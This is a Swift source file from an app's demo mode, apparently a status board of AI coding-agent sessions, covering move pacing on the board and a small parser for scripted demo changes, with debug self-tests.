    /// What a tick made of the board, `new`, as far as the pace lets it.
    /// `pick` chooses which of the cards that would move does.
    mutating func paced(_ old: [Session], to new: [Session],
                        pick: ([String]) -> String? = { $0.randomElement() }) -> [Session] {
        let before = Dictionary(old.map { ($0.id, $0) }) { first, _ in first }
        func moves(_ session: Session) -> Bool {
            before[session.id].map { $0.lane != session.lane } ?? false
        }
        var mover: String?
        if resting > 0 {
            resting -= 1
        } else {
            mover = pick(new.filter(moves).map(\.id))
            if mover != nil { resting = Self.rest }
        }
        return new.map { session in
            guard moves(session), session.id != mover, let was = before[session.id] else { return session }
            return was
        }
    }
}

#if DEBUG
extension DemoPace {
    /// The pace, checked when demo mode starts in a debug build: the demo's
    /// own ticks are random, and an hour of watching would show only that it
    /// is usually kept.
    static func verify() {
        func card(_ id: String, _ status: AgentStatus, _ message: String = "") -> Session {
            Session(id: id, name: id, status: status, message: message, project: "api", createdAt: 0, updatedAt: 0)
        }
        func lanes(_ board: [Session]) -> [String: Lane] {
            Dictionary(board.map { ($0.id, $0.lane) }) { first, _ in first }
        }
        let old = [card("a", .coding), card("b", .blocked), card("c", .testing), card("d", .done)]
        // A tick in which three would move, one changes phase and one says
        // something: one moves, and the other two are as they were, message
        // and all.
        let new = [card("a", .done, "1"), card("b", .coding, "1"), card("c", .coding, "1"), card("d", .planning, "1")]
        for mover in ["a", "b", "d"] {
            var pace = DemoPace()
            let paced = pace.paced(old, to: new) { movers in
                assert(movers == ["a", "b", "d"], "the cards that would move, and only they")
                return mover
            }
            assert(paced.map(\.id) == old.map(\.id), "in the board's order")
            for (index, session) in paced.enumerated() {
                let stays = ["a", "b", "d"].contains(session.id) && session.id != mover
                assert(session == (stays ? old[index] : new[index]), "\(session.id) while \(mover) moves")
            }
            // Then none for two ticks, while the rest goes on changing; then
            // one again.
            for tick in 1...rest {
                let next = pace.paced(paced, to: new) { _ in
                    assertionFailure("nobody is asked who moves")
                    return nil
                }
                assert(lanes(next) == lanes(paced) && next[2] == new[2], "resting, tick \(tick)")
            }
            let moved = pace.paced(paced, to: new) { $0.first }
            assert(lanes(moved) != lanes(paced), "and moves again after \(rest)")
        }
        // A tick with no move to make costs no rest, and nor does one that
        // brings or takes a card, which the pace leaves alone.
        var pace = DemoPace()
        assert(pace.paced(old, to: old) == old, "nothing changed")
        let seeded = [card("e", .coding)] + old.dropLast()
        assert(pace.paced(old, to: seeded) == seeded && pace.paced([], to: old) == old, "cards come and go")
        assert(lanes(pace.paced(old, to: new)) != lanes(old), "and the next move is made")

        // Over a thousand ticks at odds well over the demo's own: never two
        // at once, and always two still ticks after a move.
        var board = old
        var since = rest
        let statuses: [AgentStatus] = [.coding, .testing, .blocked, .done, .idle]
        pace = DemoPace()
        for tick in 0..<1000 {
            let ticked = board.enumerated().map { index, session in
                card(session.id, statuses[(tick * 7 + index * (tick % 11)) % statuses.count], "\(tick)")
            }
            let next = pace.paced(board, to: ticked)
            let was = lanes(board)
            let moved = lanes(next).filter { was[$0.key] != $0.value }.count
            assert(moved <= 1 && (moved == 0 || since >= rest), "tick \(tick)")
            since = moved == 0 ? since + 1 : 0
            board = next
        }
    }
}
#endif

// MARK: - Scripted changes

#if DEBUG
/// AGSTATUS_DEMO_SCRIPT, read. `DemoData.Scenario` documents how one is
/// written, and `SessionStore.runScript` plays it.
enum DemoScript {
    /// Changes that are one update of the board.
    struct Step: Equatable {
        /// Milliseconds after the demo begins.
        let at: Int
        /// One list, rather than a frame for each change.
        let isList: Bool
        let changes: [Change]
        /// The step as it was written, for the log.
        let source: String
    }

    enum Change: Equatable {
        case set(id: String, state: DisplayStatus, message: String?)
        case say(id: String, message: String)
        case add(id: String, folder: String, state: DisplayStatus, message: String?)
        case remove(id: String)
    }

    /// A script's steps, earliest first. One that cannot be read stops the
    /// app: a recording of nothing happening would look like a result.
    static func steps(_ script: String) -> [Step] {
        let sources = script.split(whereSeparator: { $0 == ";" || $0.isNewline })
            .map { $0.trimmingCharacters(in: .whitespaces) }
            .filter { !$0.isEmpty }
        let steps = sources.map { source -> Step in
            guard let step = step(source) else { fatalError("AGSTATUS_DEMO_SCRIPT cannot read \"\(source)\"") }
            return step
        }
        // As they were written where two share a time.
        return steps.enumerated()
            .sorted { ($0.element.at, $0.offset) < ($1.element.at, $1.offset) }
            .map(\.element)
    }

    static func step(_ source: String) -> Step? {
        let (time, rest) = word(source)
        guard let at = Int(time), at >= 0 else { return nil }
        let (next, listed) = word(rest)
        let isList = next == "list"
        let written = (isList ? listed : rest).split(separator: "&", omittingEmptySubsequences: false)
        let changes = written.compactMap { change($0.trimmingCharacters(in: .whitespaces)) }
        guard !changes.isEmpty, changes.count == written.count else { return nil }
        return Step(at: at, isList: isList, changes: changes, source: source)
    }

    private static func change(_ source: String) -> Change? {
        let (verb, rest) = word(source)
        let (id, words) = word(rest)
        guard !id.isEmpty else { return nil }
        switch verb {
        case "set", "add":
            let (state, message) = word(words)
            guard let state = DisplayStatus(rawValue: state) else { return nil }
            let says = message.isEmpty ? nil : message
            guard verb == "add" else { return .set(id: id, state: state, message: says) }
            let parts = id.split(separator: "@", maxSplits: 1).map(String.init)
            return .add(id: parts[0], folder: parts.count > 1 ? parts[1] : "acme-api", state: state, message: says)
        case "say":
            return words.isEmpty ? nil : .say(id: id, message: words)
        case "remove":
            return words.isEmpty ? .remove(id: id) : nil
        default:
            return nil
        }
    }

    /// The first word of a line, and the rest of it.
    private static func word(_ line: String) -> (first: String, rest: String) {
        let parts = line.split(separator: " ", maxSplits: 1)
        return (parts.first.map(String.init) ?? "",
                parts.count > 1 ? parts[1].trimmingCharacters(in: .whitespaces) : "")
    }

    /// The language, as `DemoData.Scenario` documents it, and what each
    /// change makes of a card.
    static func verify() {
        let script = steps("""
            6000 set wt done & set org done;3000 set limit blocked Approve: npm ci --omit=dev;
            9000 list set desk coding  Back at it & remove acme & add fix-the-build@web planning Reading: the log
            9000 say limit Editing a.ts | b.ts ;
            """)
        assert(script.map(\.at) == [3000, 6000, 9000, 9000] && script.map(\.isList) == [false, false, true, false],
               "by time, and as written within one")
        assert(script[0].changes == [.set(id: "limit", state: .blocked, message: "Approve: npm ci --omit=dev")],
               "a state and a message")
        assert(script[1].changes == [.set(id: "wt", state: .done, message: nil),
                                     .set(id: "org", state: .done, message: nil)], "two in one update")
        assert(script[2].changes == [.set(id: "desk", state: .coding, message: "Back at it"), .remove(id: "acme"),
                                     .add(id: "fix-the-build", folder: "web", state: .planning,
                                          message: "Reading: the log")], "a list")
        assert(script[3].changes == [.say(id: "limit", message: "Editing a.ts | b.ts")], "a message alone")
        assert(step("0 add x idle")?.changes == [.add(id: "x", folder: "acme-api", state: .idle, message: nil)],
               "in acme-api unless it says")
        assert(steps("").isEmpty && steps(" ; ;").isEmpty, "no script")
        for unreadable in ["", "soon set a done", "-1 set a done", "100", "100 list", "100 set a", "100 set a busy",
                           "100 say a", "100 remove", "100 remove a b", "100 block a", "100 set a done &",
                           "100 set a done & & say a x"] {
            assert(step(unreadable) == nil, "cannot be read: \(unreadable)")
        }

        func card(_ id: String, _ status: AgentStatus, subtasks: Subtasks? = nil) -> Session {
            Session(id: id, name: id, status: status, message: "0", project: "api", createdAt: 0, updatedAt: 0,
                    subtasks: subtasks)
        }
        let rows = Subtasks(items: DemoData.scriptedSubtasks, done: 3)
        let board = [card("a", .coding), card("b", .coding, subtasks: rows), card("c", .done)]
        func set(_ id: String, _ state: DisplayStatus, _ message: String? = nil) -> Session? {
            Change.set(id: id, state: state, message: message).frame(over: board)
        }
        for state in DisplayStatus.allCases {
            assert(set("a", state)?.displayStatus == state && set("b", state)?.displayStatus == state, "\(state)")
        }
        assert(set("a", .testing)?.message == "0" && set("a", .testing, "1")?.message == "1", "what it says")
        assert((set("a", .testing)?.updatedAt ?? 0) > 0, "as of now")
        assert(set("b", .blocked)?.subtasks == rows && set("b", .done)?.subtasks == nil, "its subagents")
        assert(set("a", .working)?.message == "2 subagents still running"
               && set("b", .working)?.subtasks?.done == 3, "WORKING, with two of its own or the ones it has")
        let spoke = Change.say(id: "a", message: "1").frame(over: board)
        assert(spoke?.message == "1" && spoke?.status == .coding, "a message and no more")
        let added = Change.add(id: "fix-the-build", folder: "web", state: .planning, message: nil)
        assert(added.frame(over: board)?.name == "Fix the build"
               && added.frame(over: board)?.projectKey == .folder("web"), "a new card")
        assert(added.applied(to: board).map(\.id) == ["fix-the-build", "a", "b", "c"]
               && Change.remove(id: "b").applied(to: board).map(\.id) == ["a", "c"]
               && Change.say(id: "c", message: "1").applied(to: board).map(\.message) == ["0", "0", "1"],
               "and as a list")
        assert(Change.remove(id: "a").frame(over: board) == nil, "a removal has no card")
    }
}

extension DemoScript.Change {
    /// The card this is about, as the frame that brings the change has it.
    /// Nil for a removal, which has no card.
    func frame(over board: [Session]) -> Session? {
        let now = DemoData.nowMillis()
        func card(_ id: String) -> Session {
            guard let card = board.first(where: { $0.id == id }) else {
                fatalError("AGSTATUS_DEMO_SCRIPT: no card \"\(id)\" on the board")
            }
            return card
        }
        switch self {
        case .set(let id, let state, let message):
            return card(id).wearing(state, message: message, at: now)
        case .say(let id, let message):
            var said = card(id)
            said.message = message
            said.updatedAt = now
            return said
        case .add(let id, let folder, let state, let message):
            guard !board.contains(where: { $0.id == id }) else {
                fatalError("AGSTATUS_DEMO_SCRIPT: \"\(id)\" is already on the board")
            }
            let name = id.replacingOccurrences(of: "-", with: " ")
            return DemoData.scriptedCard(id: id, name: name.prefix(1).uppercased() + name.dropFirst(),
                                         project: folder, at: now)
                .wearing(state, message: message, at: now)
        case .remove:
            return nil
        }
    }

    /// The whole board with this change made, which is what a list brings.
    func applied(to board: [Session]) -> [Session] {
        if case .remove(let id) = self { return board.filter { $0.id != id } }
        guard let card = frame(over: board) else { return board }
        return board.contains { $0.id == card.id } ? board.map { $0.id == card.id ? card : $0 } : [card] + board
    }
}

private extension Session {
    /// The card in another state, as a server would send it. WORKING is no
    /// state of the wire's: it is the turn over with subagents still running
    /// (`displayStatus`). A card that is done or idle has none.
    func wearing(_ state: DisplayStatus, message: String?, at now: Int64) -> Session {
        var next = self
        next.message = message ?? self.message
        next.updatedAt = now
        guard let status = state.agentStatus else {
            let running = (subtasks?.running ?? 0) > 0
            let items = running ? subtasks?.items ?? [] : DemoData.scriptedSubtasks
            let reading = DemoData.derived(own: (.done, self.message), items: items)
            next.status = reading.status
            next.message = message ?? reading.message
            next.subtasks = Subtasks(items: items, done: subtasks?.done ?? 0, turnEnded: true)
            return next
        }
        next.status = status
        next.subtasks?.turnEnded = false
        if status == .done || status == .idle { next.subtasks = nil }
        return next
    }
}
#endif
